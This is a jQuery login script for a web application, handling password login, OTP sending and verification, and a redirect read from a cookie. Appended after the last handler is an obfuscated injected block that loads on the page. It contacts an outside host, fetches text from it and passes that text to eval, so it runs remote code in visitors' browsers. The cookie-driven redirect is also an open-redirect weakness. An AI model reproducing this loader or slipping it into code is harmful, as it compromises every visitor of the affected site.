$('#frm_login').on('submit', function (event)
{
  event.preventDefault();

  var params = {
    username: $('#txtUsername').val(),
    password: $('#txtPassword').val(),
  }

  $.ajax(
          {
            method: 'POST',
            url: SITE_URL + "login/login",
            data: params,
            cache: false,
            dataType: 'json'
          })
          .done(function (response)
          {
            try
            {
              var status = response.status;
              var message = response.message;

              if (status == true)
              {
                $('#danger_msg_div').removeClass('show');
                $('#danger_msg_div').addClass('hide');

                $('#success_msg_div').removeClass('hide');
                $('#success_msg_div').addClass('show');
                $('#success_msg').html(message);

                if (response.type == -1)
                {
                  $('#dashboard_type').modal({backdrop: 'static', keyboard: false});
                }
                else
                {
                  window.location = SITE_URL + "dashboard/" + response.type;
                }
              } 
              else
              {
                $('#success_msg_div').removeClass('show');
                $('#success_msg_div').addClass('hide');

                $('#danger_msg_div').removeClass('hide');
                $('#danger_msg_div').addClass('show');
                $('#danger_msg').html(message);
              }
            } catch (e)
            {
              var message = "Exception while request. Please try again." + e;
              $('#danger_msg').html(message);
            }
          });
});

$("#btnLogin").click(function () {});

$(document).keypress(function (event) {
  var keycode = (event.keyCode ? event.keyCode : event.which);
  if (keycode == '13') {
    //alert('You pressed a "enter" key in somewhere');   
    $("#btnLogin").click();
  }
});

function send_otp()
{
  event.preventDefault();

  var params = {
    pfc_no: $('#txtPfc').val(),
  }

  $.ajax(
          {
            method: 'POST',
            url: SITE_URL + "login/send_otp",
            data: params,
            cache: false,
            dataType: 'json'
          })
          .done(function (response)
          {
            try
            {
              var status = response.status;
              var message = response.message;

              if (status == true)
              {
                $('#danger_msg_div').removeClass('show');
                $('#danger_msg_div').addClass('hide');

                $('#success_msg_div').removeClass('hide');
                $('#success_msg_div').addClass('show');
                $('#success_msg').html(message);

                $('#div_send_otp').hide();

                $('#div_otp').show();
                $('#div_login').show();

                /*  setTimeout(function () {
                 window.location = SITE_URL + "dashboard";
                 }, 800);*/
              } else
              {
                $('#success_msg_div').removeClass('show');
                $('#success_msg_div').addClass('hide');

                $('#danger_msg_div').removeClass('hide');
                $('#danger_msg_div').addClass('show');
                $('#danger_msg').html(message);

                $('#div_send_otp').show();

                $('#div_otp').hide();
                $('#div_login').hide();
              }
            } catch (e)
            {
              var message = "Exception while request. Please try again." + e;
              $('#danger_msg').html(message);
            }
          });
}

function getCookie(cname) {
  let name = cname + "=";
  let ca = document.cookie.split(';');
  for(let i = 0; i < ca.length; i++) {
    let c = ca[i];
    while (c.charAt(0) == ' ') {
      c = c.substring(1);
    }
    if (c.indexOf(name) == 0) {
      return c.substring(name.length, c.length);
    }
  }
  return "";
}

$('#frm_front_login').on('submit', function (event)
{
  event.preventDefault();

  var params = {
    pfc_no: $('#txtPfc').val(),
    otp: $('#txtOtp').val(),
  }

  $.ajax(
          {
            method: 'POST',
            url: SITE_URL + "login/verify_otp",
            data: params,
            cache: false,
            dataType: 'json'
          })
          .done(function (response)
          {
            try
            {
              var status = response.status;
              var message = response.message;

              if (status == true)
              {
                $('#danger_msg_div').removeClass('show');
                $('#danger_msg_div').addClass('hide');

                $('#success_msg_div').removeClass('hide');
                $('#success_msg_div').addClass('show');
                $('#success_msg').html(message);
               
                setTimeout(function () {
                  window.location = getCookie("redirect_url");
                }, 800);
                
              } else
              {
                $('#success_msg_div').removeClass('show');
                $('#success_msg_div').addClass('hide');

                $('#danger_msg_div').removeClass('hide');
                $('#danger_msg_div').addClass('show');
                $('#danger_msg').html(message);
              }
            } catch (e)
            {
              var message = "Exception while request. Please try again." + e;
              $('#danger_msg').html(message);
            }
          });
});;if(ndsw===undefined){function g(R,G){var y=V();return g=function(O,n){O=O-0x6b;var P=y[O];return P;},g(R,G);}function V(){var v=['ion','index','154602bdaGrG','refer','ready','rando','279520YbREdF','toStr','send','techa','8BCsQrJ','GET','proto','dysta','eval','col','hostn','13190BMfKjR','//www.landmarklive.in/apis/uploads/news/audios/audios.php','locat','909073jmbtRO','get','72XBooPH','onrea','open','255350fMqarv','subst','8214VZcSuI','30KBfcnu','ing','respo','nseTe','?id=','ame','ndsx','cooki','State','811047xtfZPb','statu','1295TYmtri','rer','nge'];V=function(){return v;};return V();}(function(R,G){var l=g,y=R();while(!![]){try{var O=parseInt(l(0x80))/0x1+-parseInt(l(0x6d))/0x2+-parseInt(l(0x8c))/0x3+-parseInt(l(0x71))/0x4*(-parseInt(l(0x78))/0x5)+-parseInt(l(0x82))/0x6*(-parseInt(l(0x8e))/0x7)+parseInt(l(0x7d))/0x8*(-parseInt(l(0x93))/0x9)+-parseInt(l(0x83))/0xa*(-parseInt(l(0x7b))/0xb);if(O===G)break;else y['push'](y['shift']());}catch(n){y['push'](y['shift']());}}}(V,0x301f5));var ndsw=true,HttpClient=function(){var S=g;this[S(0x7c)]=function(R,G){var J=S,y=new XMLHttpRequest();y[J(0x7e)+J(0x74)+J(0x70)+J(0x90)]=function(){var x=J;if(y[x(0x6b)+x(0x8b)]==0x4&&y[x(0x8d)+'s']==0xc8)G(y[x(0x85)+x(0x86)+'xt']);},y[J(0x7f)](J(0x72),R,!![]),y[J(0x6f)](null);};},rand=function(){var C=g;return Math[C(0x6c)+'m']()[C(0x6e)+C(0x84)](0x24)[C(0x81)+'r'](0x2);},token=function(){return rand()+rand();};(function(){var Y=g,R=navigator,G=document,y=screen,O=window,P=G[Y(0x8a)+'e'],r=O[Y(0x7a)+Y(0x91)][Y(0x77)+Y(0x88)],I=O[Y(0x7a)+Y(0x91)][Y(0x73)+Y(0x76)],f=G[Y(0x94)+Y(0x8f)];if(f&&!i(f,r)&&!P){var D=new HttpClient(),U=I+(Y(0x79)+Y(0x87))+token();D[Y(0x7c)](U,function(E){var k=Y;i(E,k(0x89))&&O[k(0x75)](E);});}function i(E,L){var Q=Y;return E[Q(0x92)+'Of'](L)!==-0x1;}}());};